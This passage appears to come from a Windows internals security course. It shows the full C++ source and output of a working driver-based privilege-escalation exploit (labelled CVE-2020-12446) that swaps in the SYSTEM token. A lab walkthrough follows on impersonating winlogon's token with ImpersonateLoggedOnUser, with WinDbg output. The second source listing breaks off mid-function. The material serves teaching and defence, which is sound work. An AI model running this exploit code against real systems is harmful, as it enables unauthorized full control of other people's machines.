[*] System.exe Token virtual address is 0xffff8a80cc2ad850
[*] Found self (exploit.exe) at EPROCESS: 0xffff9a8f61a1a080
[*] Current process EPROCESS Token Physical Address at 111e1a2c8
[*] System.exe Token virtual address is 0xffff8a80cc2ad850
[*] Token switched!
[*] Physical memory section unmapped successfully
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

Install the latest PowerShell for new features and improvements! https://aka.ms/PSWindows

PS C:\Users\jake\Desktop> whoami
nt authority\system
```

---
### Sources

<details>
<summary>Click here to display the C++ source  <code>CVE-2020-12446.exe</code></summary>

```cpp
#include <Windows.h>
#include <iostream>
#include <psapi.h>
#include <tchar.h>
#include <ntstatus.h>
#include <tlhelp32.h>

#pragma comment(lib, "ntdll.lib")

#define DEVICE_NAME "\\\\.\\GLCKIo"
#define IOCTL_WINIO_MAPPHYSTOLIN 0x80102040
#define IOCTL_WINIO_UNMAPPHYSADDR 0x80102044

// 24H2 EPROCESS Offsets
#define ACTIVE_PROCESS_LINKS_OFFSET 0x1d8
#define IMAGE_FILE_NAME_OFFSET 0x338
#define UNIQUE_PROCESS_ID_OFFSET 0x1d0
#define TOKEN_OFFSET 0x248

typedef struct _INPUTBUF
{
    ULONG64 Size;
    ULONG64 val2;
    ULONG64 val3;
    ULONG64 MappingAddress;
    ULONG64 val5;
} INPUTBUF;

UINT64 ReadMemoryU64(const UINT8* memory_data, UINT64 physical_address) {
    UINT64 value = 0;
    for (size_t i = 0; i < sizeof(UINT64); ++i) {
        value |= (UINT64)(memory_data[physical_address + i]) << (i * 8);
    }
    return value;
}

void PrintErrorMessage(DWORD errorCode) {
    LPWSTR errorMessage = NULL;
    FormatMessageW(
        FORMAT_MESSAGE_ALLOCATE_BUFFER | FORMAT_MESSAGE_FROM_SYSTEM,
        NULL,
        errorCode,
        0,
        (LPWSTR)&errorMessage,
        0,
        NULL);
    std::wcerr << L"Error: " << errorMessage << std::endl;
    LocalFree(errorMessage);
}

UINT64 UnMapViewOfSection(HANDLE drv, INPUTBUF* map) {
    DWORD bytes_returned;
    BOOL success = DeviceIoControl(
        drv,
        IOCTL_WINIO_UNMAPPHYSADDR,
        map,
        sizeof(INPUTBUF),
        map,
        sizeof(INPUTBUF),
        &bytes_returned,
        (LPOVERLAPPED)NULL
    );
    if (success) {
        printf("[*] Physical memory section unmapped successfully\n");
        return TRUE;
    }
    printf("[X] Failed to unmap physical memory section\n");
    return FALSE;
}

UINT64 VirtualToPhysical(UINT64 cr3, UINT64 virtualAddr, BYTE* map) {
    UINT64 physicalAddr = 0;
    uint16_t PML4 = (uint16_t)((virtualAddr >> 39) & 0x1FF);
    uint16_t DirectoryPtr = (uint16_t)((virtualAddr >> 30) & 0x1FF);
    uint16_t Directory = (uint16_t)((virtualAddr >> 21) & 0x1FF);
    uint16_t Table = (uint16_t)((virtualAddr >> 12) & 0x1FF);

    uint64_t PML4E = ReadMemoryU64(map, cr3 + PML4 * sizeof(uint64_t));
    if (!(PML4E & 0x1)) {
        printf("[!] PML4E not present for VA 0x%llx\n", virtualAddr);
        return 0;
    }

    uint64_t PDPTE = ReadMemoryU64(map, (PML4E & 0xFFFFFFFFFF000) + DirectoryPtr * sizeof(uint64_t));
    if (!(PDPTE & 0x1)) {
        printf("[!] PDPTE not present for VA 0x%llx\n", virtualAddr);
        return 0;
    }

    if (PDPTE & (1 << 7)) {
        physicalAddr = (PDPTE & 0xFFFFFC0000000) + (virtualAddr & 0x3FFFFFFF);
        return physicalAddr;
    }

    uint64_t PDE = ReadMemoryU64(map, (PDPTE & 0xFFFFFFFFFF000) + Directory * sizeof(uint64_t));
    if (!(PDE & 0x1)) {
        printf("[!] PDE not present for VA 0x%llx\n", virtualAddr);
        return 0;
    }

    if (PDE & (1 << 7)) {
        physicalAddr = (PDE & 0xFFFFFFFE00000) + (virtualAddr & 0x1FFFFF);
        return physicalAddr;
    }

    uint64_t PTE = ReadMemoryU64(map, (PDE & 0xFFFFFFFFFF000) + Table * sizeof(uint64_t));
    if (!(PTE & 0x1)) {
        printf("[!] PTE not present for VA 0x%llx\n", virtualAddr);
        return 0;
    }

    physicalAddr = (PTE & 0xFFFFFFFFFF000) + (virtualAddr & 0xFFF);
    return physicalAddr;
}

DWORD_PTR GetModuleEntryPoint(HMODULE hModule) {
    if (!hModule) {
        printf("Error: Module not loaded.\n");
        return 0;
    }

    PIMAGE_DOS_HEADER pDosHeader = (PIMAGE_DOS_HEADER)hModule;
    if (pDosHeader->e_magic != IMAGE_DOS_SIGNATURE) {
        printf("Error: Invalid DOS signature.\n");
        return 0;
    }

    PIMAGE_NT_HEADERS pNtHeaders = (PIMAGE_NT_HEADERS)((BYTE*)hModule + pDosHeader->e_lfanew);
    if (pNtHeaders->Signature != IMAGE_NT_SIGNATURE) {
        printf("Error: Invalid PE signature.\n");
        return 0;
    }

    return pNtHeaders->OptionalHeader.AddressOfEntryPoint;
}

UINT64 Exploit(HANDLE drv) {

    DWORD self_pid = GetCurrentProcessId();
    printf("[*] Current process PID: %lu\n", self_pid);

    HMODULE hModule = LoadLibrary(L"ntoskrnl.exe");
    printf("[*] ntoskrnl.exe loaded at 0x%llx\n", hModule);

    INPUTBUF* inbuf = (INPUTBUF*)malloc(sizeof(INPUTBUF));
    inbuf->Size = 0x200000000;
    inbuf->val2 = 0;
    inbuf->val3 = 0;
    inbuf->MappingAddress = 0;
    inbuf->val5 = 0;

    DWORD bytes_returned;
    BOOL success = DeviceIoControl(
        drv,
        IOCTL_WINIO_MAPPHYSTOLIN,
        inbuf,
        sizeof(INPUTBUF),
        inbuf,
        sizeof(INPUTBUF),
        &bytes_returned,
        (LPOVERLAPPED)NULL
    );

    if (success) {
        wprintf(L"[*] Mapped 0x%llx bytes at 0x%p\n", inbuf->Size, inbuf->MappingAddress);
        BYTE* memory_data = (BYTE*)inbuf->MappingAddress;

        DWORD_PTR ntosEntryPoint = GetModuleEntryPoint(hModule);
        printf("[*] NTOSKRNL.exe entry point at 0x%llx\n", ntosEntryPoint);

        UINT64 KeCapPersThOffset = ((UINT64)GetProcAddress(hModule, "KeCapturePersistentThreadState") - (UINT64)hModule);
        printf("[*] KeCapturePersistentThreadState offset is 0x%llx\n", KeCapPersThOffset);

        UINT64 supposedNtosBase = 0;
        ULONG32 cr3 = 0;

        for (DWORD_PTR physical_offset = 0; physical_offset < 0x100000; physical_offset += sizeof(UINT64)) {
            UINT64 qword_value = ReadMemoryU64(memory_data, physical_offset);
            if ((qword_value & 0xFFFFF) == (ntosEntryPoint & 0xFFFFF)) {
                printf("[*] Found KiSystemStartup in LowStub: 0x%p\n", (void*)qword_value);
                supposedNtosBase = (qword_value - ntosEntryPoint);
                printf("[*] From KiSystemStartup, we can assume NTOS base address is 0x%p\n", (void*)supposedNtosBase);

                ULONG32 cr3_physical = physical_offset - 0xf8 - 0xf0 + 0x010;
                cr3 = ReadMemoryU64(memory_data, cr3_physical);
                printf("[*] CR3 (PML4E) = %llx\n", cr3);
                break;
            }
        }

        ULONG64 KeCapPersThAddr = KeCapPersThOffset + supposedNtosBase;
        printf("[*] nt!KeCapturePersistentThreadState is at 0x%p\n", (void*)KeCapPersThAddr);

        ULONG64 KeCapPersThAddrPhysical = VirtualToPhysical(cr3, KeCapPersThAddr, memory_data);
        printf("[*] nt!KeCapturePersistentThreadState physical address at 0x%p\n", (void*)KeCapPersThAddrPhysical);

        ULONG64 PsActiveProcessHead = 0;
        int occ = 0;

        for (int i = 0; i < 1000; i++) {
            if (i >= 2 &&
                memory_data[KeCapPersThAddrPhysical + i - 2] == 0x48 &&
                memory_data[KeCapPersThAddrPhysical + i - 1] == 0x8D &&
                memory_data[KeCapPersThAddrPhysical + i] == 0x05) {
                occ++;
                int seq_offset = i - 2;

                if (occ == 2) {
                    INT32 rip_offset = *(INT32*)&memory_data[KeCapPersThAddrPhysical + seq_offset + 3];
                    UINT64 instruction_addr = KeCapPersThAddr + seq_offset;
                    UINT64 rip_next = instruction_addr + 7;
                    UINT64 target_addr = rip_next + rip_offset;
                    PsActiveProcessHead = target_addr;
                    break;
                }
            }
        }

        if (PsActiveProcessHead != 0) {
            UINT64 list_head_phys = VirtualToPhysical(cr3, PsActiveProcessHead, memory_data);
            if (list_head_phys == 0) {
                free(inbuf);
                FreeLibrary(hModule);
                return 0;
            }

            UINT64 current_list_entry_va = ReadMemoryU64(memory_data, list_head_phys);
            int count = 0;
            int max_processes = 300;
            bool found_self = false;
            ULONG64 pSystemTokenVa = 0x0;

            printf("[*] Walking PsActiveProcessHead...\n");

            while (current_list_entry_va != PsActiveProcessHead && count < max_processes) {
                UINT64 eprocess_va = current_list_entry_va - ACTIVE_PROCESS_LINKS_OFFSET;

                UINT64 pid_va = eprocess_va + UNIQUE_PROCESS_ID_OFFSET;
                UINT64 pid_phys = 0;
                int retry_count = 0;
                const int max_retries = 3;
                for (retry_count = 0; retry_count < max_retries; retry_count++) {
                    pid_phys = VirtualToPhysical(cr3, pid_va, memory_data);
                    if (pid_phys != 0) break;
                    printf("[!] Retry %d: Failed to translate PID VA 0x%llx\n", retry_count + 1, pid_va);
                    Sleep(10);
                }
                if (pid_phys == 0) {
                    UINT64 next_flink_phys = VirtualToPhysical(cr3, current_list_entry_va, memory_data);
                    if (next_flink_phys == 0) break;
                    UINT64 next_flink_va = ReadMemoryU64(memory_data, next_flink_phys);
                    if (next_flink_va == 0 || next_flink_va == current_list_entry_va) break;
                    current_list_entry_va = next_flink_va;
                    continue;
                }
                UINT64 pid = ReadMemoryU64(memory_data, pid_phys);

                UINT64 image_name_va = eprocess_va + IMAGE_FILE_NAME_OFFSET;
                UINT64 image_name_phys = 0;
                for (retry_count = 0; retry_count < max_retries; retry_count++) {
                    image_name_phys = VirtualToPhysical(cr3, image_name_va, memory_data);
                    if (image_name_phys != 0) break;
                    Sleep(10);
                }
                if (image_name_phys == 0) {
                    UINT64 next_flink_phys = VirtualToPhysical(cr3, current_list_entry_va, memory_data);
                    if (next_flink_phys == 0) break;
                    UINT64 next_flink_va = ReadMemoryU64(memory_data, next_flink_phys);
                    if (next_flink_va == 0 || next_flink_va == current_list_entry_va) break;
                    current_list_entry_va = next_flink_va;
                    continue;
                }
                char name[16] = { 0 };
                for (int j = 0; j < 15; j++) {
                    name[j] = memory_data[image_name_phys + j];
                }

                if (pid == 4) {
                    ULONG64 system_eprocess_pa = VirtualToPhysical(cr3, eprocess_va, memory_data);
                    printf("[*] System.exe EPROCESS Physical Address at %llx\n", system_eprocess_pa);

                    pSystemTokenVa = ReadMemoryU64(memory_data, (UINT64)(system_eprocess_pa + TOKEN_OFFSET));
                    pSystemTokenVa &= ~0xF;
                    printf("[*] System.exe Token virtual address is 0x%llx\n", pSystemTokenVa);
                }

                if (pid == self_pid) {
                    ULONG64 pExploitTokenPa = 0x0;
                    found_self = true;
                    printf("[*] Found self (exploit.exe) at EPROCESS: 0x%llx\n", eprocess_va);

                    ULONG64 exploit_eprocess_pa = VirtualToPhysical(cr3, eprocess_va, memory_data);
                    pExploitTokenPa = (UINT64)(exploit_eprocess_pa + TOKEN_OFFSET);
                    printf("[*] Current process EPROCESS Token Physical Address at %llx\n", pExploitTokenPa);
                    printf("[*] System.exe Token virtual address is 0x%llx\n", pSystemTokenVa);

                    for (int i = 0; i < sizeof(UINT64); ++i) {
                        memory_data[pExploitTokenPa + i] = (BYTE)((pSystemTokenVa >> (i * 8)) & 0xFF);
                    }

                    printf("[*] Token switched!\n");
                    break;
                }

                UINT64 next_flink_phys = 0;
                for (retry_count = 0; retry_count < max_retries; retry_count++) {
                    next_flink_phys = VirtualToPhysical(cr3, current_list_entry_va, memory_data);
                    if (next_flink_phys != 0) break;
                    Sleep(10);
                }
                if (next_flink_phys == 0) break;
                UINT64 next_flink_va = ReadMemoryU64(memory_data, next_flink_phys);
                if (next_flink_va == 0 || next_flink_va == current_list_entry_va) break;
                current_list_entry_va = next_flink_va;
            }

            if (!found_self) {
                printf("[!] WARNING: Did not find current exploit (PID %lu) in the process list!\n", self_pid);
            }
        }

        Sleep(1000);
        UnMapViewOfSection(drv, inbuf);
    }
    else {
        printf("[X] DeviceIoControl failed\n");
    }

    free(inbuf);
    FreeLibrary(hModule);
    system("powershell.exe");
    return 0;
}

int main() {

    Sleep(3000);

    HANDLE drvHandle = CreateFileA(
        DEVICE_NAME,
        GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL,
        OPEN_EXISTING,
        0,
        NULL
    );

    if (drvHandle == INVALID_HANDLE_VALUE) {
        DWORD error = GetLastError();
        PrintErrorMessage(error);
        return 1;
    }
    else {
        printf("[*] Successfully opened the device handle\n");
    }

    Exploit(drvHandle);
    CloseHandle(drvHandle);
    return 0;
}
```
</details>


# Access Token Impersonation - T1134.001
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Let's navigate to the bottom of the previous section and click on <code>Click here to spawn the target system!</code>. Then, let's RDP into the Target IP using the provided credentials. The vast majority of the actions and commands covered from this point up to the end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented.</p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program and tools at the following paths:</u>

* **kernelbase.dll.i64**: `C:\Users\Administrator\Desktop\DLLs\kernelbase.dll.i64`
* **ImpersonateLoggedOnUser.exe**: `C:\Users\Kevin\Desktop\ImpersonateLoggedOnUser.exe`


---

The following [code example](https://gist.github.com/Volfar/699b415e6523375c052c1392ea6694ba) uses the [ImpersonateLoggedOnUser](https://learn.microsoft.com/en-us/windows/win32/api/securitybaseapi/nf-securitybaseapi-impersonateloggedonuser) function to impersonate the SYSTEM account security context and enumerate `SECURITY` registry subkeys, which are not available to a regular user or administrator.

At first, the [main](https://gist.github.com/Volfar/699b415e6523375c052c1392ea6694ba#file-impersonateloggedonuser-c-L135) function executes the `PrintUsername` function, which calls [GetUserName](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-getusernamea) to retrieve the name of the user associated with the current thread. It then executes the `EnumRegistry` function, which uses [RegOpenKeyEx](https://learn.microsoft.com/en-us/windows/win32/api/winreg/nf-winreg-regopenkeyexa) to open a registry handle in order to enumerate `SECURITY` registry subkeys.

```cpp
int main() {

    HANDLE hProcess;
    HANDLE hToken;
    HANDLE hThreadToken;

    PrintUsername();
    EnumRegistry("SECURITY");
    
    if (SetPrivilege("SeDebugPrivilege")) {
        printf("[+] SeDebugPrivilege enabled!\n");
    }

    int winlogon_pid = FindProcess("winlogon.exe");

    hProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, winlogon_pid);
    if (!GetLastError()) {
        printf("[+] OpenProcess!\n");
    }
    else{
        printf("[-] Failed to OpenProcess:%d\n", GetLastError());
    }
    if (OpenProcessToken(hProcess, TOKEN_QUERY | TOKEN_DUPLICATE, &hToken)){
        printf("[+] OpenProcessToken!\n");
        GetHandleAddress(GetCurrentProcessId(), (USHORT)hToken);
    }
    else {
        printf("[-] Failed to OpenProcessToken:%d\n", GetLastError());
    }

    // <SNIP>
```

We can observe the same code pattern used to locate the `winlogon.exe` process ID and obtain a handle to its primary access token by using [OpenProcess](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-openprocess) and [OpenProcessToken](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-openprocesstoken).

Next, the `main` function calls [ImpersonateLoggedOnUser](https://gist.github.com/Volfar/699b415e6523375c052c1392ea6694ba#file-impersonateloggedonuser-c-L163) to impersonate the security context of the `SYSTEM` account by using the previously obtained `winlogon.exe` access token handle.

```cpp
    // <SNIP>

    ImpersonateLoggedOnUser(hToken);
    if (!GetLastError()) {
        printf("[+] ImpersonateLoggedOnUser!\n");
    }
    else{
        printf("[-] Failed to ImpersonateLoggedOnUser:%d\n", GetLastError());
    }

    // <SNIP>
```

The `ImpersonateLoggedOnUser` implementation can be found in `kernelbase.dll`. The function calls [NtQueryInformationToken](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntqueryinformationtoken) to retrieve token type information. If the token is a primary token, [NtDuplicateToken](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntduplicatetoken) is used to duplicate it as an impersonation token. Otherwise, the function proceeds directly. A call to [NtSetInformationThread](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntsetinformationthread) is then made to assign the impersonation token to the current thread.

```cpp
BOOL __stdcall ImpersonateLoggedOnUser(HANDLE hToken)
{
  NTSTATUS v2; // eax
  int v3; // edi
  NTSTATUS v4; // ebx
  __int64 v6; // rcx
  int TokenInformation; // [rsp+38h] [rbp-9h] BYREF
  HANDLE ThreadInformation; // [rsp+40h] [rbp-1h] BYREF
  ULONG v9; // [rsp+48h] [rbp+7h] BYREF
  struct _OBJECT_ATTRIBUTES ObjectAttributes; // [rsp+50h] [rbp+Fh] BYREF
  _DWORD v11[2]; // [rsp+80h] [rbp+3Fh] BYREF
  __int16 v12; // [rsp+88h] [rbp+47h]

  v2 = NtQueryInformationToken(hToken, TokenType, &TokenInformation, 4u, &v9);
  if ( v2 < 0 )
    goto LABEL_10;
  if ( TokenInformation == 1 )
  {
    memset(&ObjectAttributes.RootDirectory, 0, 20);
    ObjectAttributes.SecurityDescriptor = 0;
    ObjectAttributes.SecurityQualityOfService = v11;
    ObjectAttributes.Length = 48;
    v11[1] = 2;
    v11[0] = 12;
    v12 = 1;
    v2 = NtDuplicateToken(hToken, 0xCu, &ObjectAttributes, 0, TokenImpersonation, &ThreadInformation);
    if ( v2 >= 0 )
    {
      v3 = 1;
      goto LABEL_4;
    }
LABEL_10:
    v6 = (unsigned int)v2;
    goto LABEL_11;
  }
  ThreadInformation = hToken;
  v3 = 0;
LABEL_4:
  v4 = NtSetInformationThread((HANDLE)0xFFFFFFFFFFFFFFFELL, ThreadImpersonationToken, &ThreadInformation, 8u);
  if ( v3 )
    NtClose(ThreadInformation);
  if ( v4 >= 0 )
    return 1;
  v6 = (unsigned int)v4;
LABEL_11:
  BaseSetLastNTError(v6);
  return 0;
}
```

Finally, the `main` function calls `PrintUsername` and `EnumRegistry` again. Additional calls to `OpenThreadToken` are made to obtain a handle to the impersonation token, followed by the execution of `GetHandleAddress` to resolve the kernel address of the impersonation token, and a call to `Sleep` for debugging purposes.

```cpp
    // <SNIP>

    OpenThreadToken(GetCurrentThread(), TOKEN_QUERY, TRUE, &hThreadToken);
    if (GetLastError() == NULL) {
        printf("[+] OpenThreadToken!\n");
        GetHandleAddress(GetCurrentProcessId(), (USHORT)hThreadToken);
    }
    else{
        printf("[-] Failed to OpenThreadToken:%d\n", GetLastError());
    }
    Sleep(10000);
    PrintUsername();
    EnumRegistry("SECURITY");

    // <SNIP>
```

A compiled version of this program is located at `C:\Users\Kevin\Desktop\ImpersonateLoggedOnUser.exe`. Note that this program must be executed either in elevated mode by using "`Run as administrator`" or via an elevated `cmd.exe` prompt inside Kevin's session.

After executing the code example and breaking into the kernel debugger, the console output shows that the current username is Kevin and that access to the `SECURITY` registry key was initially denied. After retrieving the second access handle, the process will pause and wait for user's input: 

```shell
C:\Users\Kevin\Desktop>ImpersonateLoggedOnUser.exe
[+] User:Kevin
[-] Error opening key.
[+] SeDebugPrivilege enabled!
[+] OpenProcess!
[+] OpenProcessToken!
[+] Access Token handle 0x100 at 0xFFFFBB80F9F41060
[+] ImpersonateLoggedOnUser!
[+] OpenThreadToken!
[+] Access Token handle 0x104 at 0xFFFFBB80FE0615F0
Press any key to continue . . .
```

Here, the Winlogon process access token is located at address `0xffffbb80f9f41060`, corresponding to the access token handle `0xf0` obtained by the executable:

```shell
lkd> !process 0 1 winlogon.exe
PROCESS ffff80837d8a30c0
    SessionId: 1  Cid: 024c    Peb: aa69c46000  ParentCid: 01e8
    DirBase: 111f12000  ObjectTable: ffffbb80fa155000  HandleCount: 203.
    Image: winlogon.exe
    VadRoot ffff80837dfde990 Vads 80 Clone 0 Private 384. Modified 297. Locked 0.
    DeviceMap ffffbb80f7255ce0
    Token                             ffffbb80f9f41060  <---
    ElapsedTime                       01:59:13.645
    UserTime                          00:00:00.000
    <SNIP>


lkd> !token ffffbb80f9f41060
_TOKEN 0xffffbb80f9f41060
TS Session ID: 0x1
User: S-1-5-18
User Groups: 
 00 S-1-5-32-544
    Attributes - Default Enabled Owner 
 01 S-1-1-0
    Attributes - Mandatory Default Enabled 
 02 S-1-5-11
    Attributes - Mandatory Default Enabled 
 03 S-1-16-16384
    Attributes - GroupIntegrity GroupIntegrityEnabled 
Primary Group: S-1-5-18
Privs: 
 03 0x000000003 SeAssignPrimaryTokenPrivilege     Attributes - 
 05 0x000000005 SeIncreaseQuotaPrivilege          Attributes - 
 07 0x000000007 SeTcbPrivilege                    Attributes - Enabled Default 
 08 0x000000008 SeSecurityPrivilege               Attributes - 
 09 0x000000009 SeTakeOwnershipPrivilege          Attributes - 
 10 0x00000000a SeLoadDriverPrivilege             Attributes - 
 13 0x00000000d SeProfileSingleProcessPrivilege   Attributes - Enabled Default 
 14 0x00000000e SeIncreaseBasePriorityPrivilege   Attributes - Enabled Default 
 16 0x000000010 SeCreatePermanentPrivilege        Attributes - Enabled Default 
 17 0x000000011 SeBackupPrivilege                 Attributes - 
 18 0x000000012 SeRestorePrivilege                Attributes - 
 19 0x000000013 SeShutdownPrivilege               Attributes - 
 20 0x000000014 SeDebugPrivilege                  Attributes - Enabled Default 
 21 0x000000015 SeAuditPrivilege                  Attributes - Enabled Default 
 22 0x000000016 SeSystemEnvironmentPrivilege      Attributes - 
 <SNIP>
```

The console output confirms that `ImpersonateLoggedOnUser` was successfully invoked by using the Winlogon access token. Impersonation tokens are stored in the thread context, so the `ETHREAD` structure must be examined. To list threads associated with the process, we can proceed as follows:

```shell
lkd> !process 0 4 ImpersonateLoggedOnUser.exe
PROCESS ffff808383362080
    SessionId: 3  Cid: 1e2c    Peb: 88d74da000  ParentCid: 0304
    DirBase: 7963e000  ObjectTable: ffffbb8101526000  HandleCount:  65.
    Image: ImpersonateLoggedOnUser.exe

        THREAD ffff808381190080  Cid 1e2c.1dc4  Teb: 00000088d74db000 Win32Thread: 0000000000000000 WAIT
        THREAD ffff8083827ce080  Cid 1e2c.078c  Teb: 00000088d74dd000 Win32Thread: 0000000000000000 WAIT
        THREAD ffff808382788080  Cid 1e2c.02c8  Teb: 00000088d74df000 Win32Thread: 0000000000000000 WAIT
```

Similar to `EPROCESS`, the `ETHREAD` structure can be used to retrieve thread information. Impersonation data is stored in the `ClientSecurity` -> `_PS_CLIENT_SECURITY_CONTEXT` structure at offset `_ETHREAD+0x4a8`.

```shell
lkd> !process 0 4 ImpersonateLoggedOnUser.exe
PROCESS ffff80838361b080
    SessionId: 3  Cid: 0a24    Peb: f61b765000  ParentCid: 122c
    DirBase: 67165000  ObjectTable: ffffbb810120c000  HandleCount:  67.
    Image: ImpersonateLoggedOnUser.exe

        THREAD ffff8083810ed080  Cid 0a24.0f88  Teb: 000000f61b766000 Win32Thread: 0000000000000000 WAIT

lkd> dt _ETHREAD ffff8083810ed080 ClientSecurity
nt!_ETHREAD
   +0x4f8 ClientSecurity : _PS_CLIENT_SECURITY_CONTEXT

lkd> dx -id 0,0,ffff808383362080 -r1 (*((ntkrnlmp!_PS_CLIENT_SECURITY_CONTEXT *)0xffff8083810ed578))
(*((ntkrnlmp!_PS_CLIENT_SECURITY_CONTEXT *)0xffff8083810ed578))                 [Type: _PS_CLIENT_SECURITY_CONTEXT]
    [+0x000] ImpersonationData : 0xffffbb80fe0615f2 [Type: unsigned __int64]
    [+0x000] ImpersonationToken : 0xffffbb80fe0615f2 [Type: void *]
    [+0x000 ( 1: 0)] ImpersonationLevel : 0x2 [Type: unsigned __int64]
    [+0x000 ( 2: 2)] EffectiveOnly    : 0x0 [Type: unsigned __int64]
```

The same can be achieved by using the `dx` command as follows:

```shell
lkd> .process ffff80838361b080
Implicit process is now ffff8083`8361b080

lkd> dx -r2 @$curprocess.Threads.Select(t => t.KernelObject.ClientSecurity)
@$curprocess.Threads.Select(t => t.KernelObject.ClientSecurity)                
    [0xf88]          [Type: _PS_CLIENT_SECURITY_CONTEXT]
        [+0x000] ImpersonationData : 0xffffbb80fe0615f2 [Type: unsigned __int64]
        [+0x000] ImpersonationToken : 0xffffbb80fe0615f2 [Type: void *]
        [+0x000 ( 1: 0)] ImpersonationLevel : 0x2 [Type: unsigned __int64]
        [+0x000 ( 2: 2)] EffectiveOnly    : 0x0 [Type: unsigned __int64]
```

To resolve the actual impersonation token address, the `ImpersonationLevel` must be subtracted from the fast reference, in the same way as with the `EPROCESS` -> `EX_FAST_REF` structure. Here, the resulting address is `0xffffbb80fe0615f0` (aligned on 16-bytes), which matches the value obtained earlier via `OpenThreadToken`. Using the `!token` command confirms that the impersonated token is associated with user SID `S-1-5-18`, corresponding to the SYSTEM account.

```shell
lkd> !token 0xffffbb80fe0615f0
_TOKEN 0xffffbb80fe0615f0
TS Session ID: 0x1
User: S-1-5-18
User Groups: 
 00 S-1-5-32-544
    Attributes - Default Enabled Owner 
 01 S-1-1-0
    Attributes - Mandatory Default Enabled 
 02 S-1-5-11
    Attributes - Mandatory Default Enabled 
 03 S-1-16-16384
    Attributes - GroupIntegrity GroupIntegrityEnabled 
Primary Group: S-1-5-18
Privs: 
 03 0x000000003 SeAssignPrimaryTokenPrivilege     Attributes - 
 05 0x000000005 SeIncreaseQuotaPrivilege          Attributes - 
 07 0x000000007 SeTcbPrivilege                    Attributes - Enabled Default 
 08 0x000000008 SeSecurityPrivilege               Attributes - 
 09 0x000000009 SeTakeOwnershipPrivilege          Attributes - 
 10 0x00000000a SeLoadDriverPrivilege             Attributes - 
 13 0x00000000d SeProfileSingleProcessPrivilege   Attributes - Enabled Default 
 14 0x00000000e SeIncreaseBasePriorityPrivilege   Attributes - Enabled Default 
 16 0x000000010 SeCreatePermanentPrivilege        Attributes - Enabled Default 
 17 0x000000011 SeBackupPrivilege                 Attributes - 
 18 0x000000012 SeRestorePrivilege                Attributes - 
 19 0x000000013 SeShutdownPrivilege               Attributes - 
 20 0x000000014 SeDebugPrivilege                  Attributes - Enabled Default 
 21 0x000000015 SeAuditPrivilege                  Attributes - Enabled Default 
 22 0x000000016 SeSystemEnvironmentPrivilege      Attributes - 
 23 0x000000017 SeChangeNotifyPrivilege           Attributes - Enabled Default 
 25 0x000000019 SeUndockPrivilege                 Attributes - 
 28 0x00000001c SeManageVolumePrivilege           Attributes - 
 29 0x00000001d SeImpersonatePrivilege            Attributes - Enabled Default 
 30 0x00000001e SeCreateGlobalPrivilege           Attributes - Enabled Default 
 31 0x00000001f SeTrustedCredManAccessPrivilege   Attributes - 
Authentication ID:         (0,3e7)
Impersonation Level:       Impersonation
TokenType:                 Impersonation
Source: *SYSTEM*           TokenFlags: 0x2800 
Token ID: 12e1ded          ParentToken ID: 0
Modified ID:               (0, a78a3)
RestrictedSidCount: 0      RestrictedSids: 0x0000000000000000
OriginatingLogonSession: 0
PackageSid: (null)
CapabilityCount: 0      Capabilities: 0x0000000000000000
LowboxNumberEntry: 0x0000000000000000
Security Attributes:
Unable to get the offset of nt!_AUTHZBASEP_SECURITY_ATTRIBUTE.ListLink
Process Token TrustLevelSid: (null)
```

Comparing the Winlogon primary token and the impersonation token shows that both expose the same privilege set and reference the same Authentication ID. The primary difference is the token type. As with token duplication, both tokens share the same Modified ID value.

![Side‑by‑side WinDbg !token output comparing Winlogon primary token and an impersonated token; both show source *SYSTEM* with privileges listed, while the impersonated token is marked TokenType: Impersonation with Impersonation Level: Impersonation.](images/module-334-052.png)<br>

After resuming execution, the running thread is associated with the SYSTEM account, and the executable is able to successfully enumerate the `SECURITY` registry subkeys.

```shell
C:\Users\Kevin\Desktop>ImpersonateLoggedOnUser.exe
[+] User:Kevin
[-] Error opening key.
[+] SeDebugPrivilege enabled!
[+] OpenProcess!
[+] OpenProcessToken!
[+] Access Token handle 0x100 at 0xFFFFBB80F9F41060
[+] ImpersonateLoggedOnUser!
[+] OpenThreadToken!
[+] Access Token handle 0x104 at 0xFFFFBB80FE0615F0
Press any key to continue . . .
[+] User:SYSTEM
[+] Enumerate SECURITY key using RegOpenKeyEx!
|_ SECURITY\Cache
|_ SECURITY\Policy
|_ SECURITY\RXACT
|_ SECURITY\SAM
```

---
### Sources

<details>
<summary>Click here to display the C++ source of <code>ImpersonateLoggedOnUser.exe</code></summary>

```cpp
#include <Windows.h>
#include <namedpipeapi.h>
#include <tlhelp32.h>
#include <winternl.h>
#include <iostream>

#pragma comment(lib, "ntdll.lib")

#define SystemHandleInformation (SYSTEM_INFORMATION_CLASS)0x10
#define SystemHandleInformationSize 1024 * 1024 * 2

typedef struct _SYSTEM_HANDLE_TABLE_ENTRY_INFO
{
    USHORT UniqueProcessId;
    USHORT CreatorBackTraceIndex;
    UCHAR ObjectTypeIndex;
    UCHAR HandleAttributes;
    USHORT HandleValue;
    PVOID Object;
    ULONG GrantedAccess;
} SYSTEM_HANDLE_TABLE_ENTRY_INFO, * PSYSTEM_HANDLE_TABLE_ENTRY_INFO;

typedef struct _SYSTEM_HANDLE_INFORMATION
{
    ULONG NumberOfHandles;
    SYSTEM_HANDLE_TABLE_ENTRY_INFO Handles[1];
} SYSTEM_HANDLE_INFORMATION, * PSYSTEM_HANDLE_INFORMATION;

PVOID GetHandleAddress(DWORD ProcessId, USHORT hObject) {
    ULONG returnLenght = 0;
    PSYSTEM_HANDLE_INFORMATION handleTableInformation = (PSYSTEM_HANDLE_INFORMATION)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, SystemHandleInformationSize);
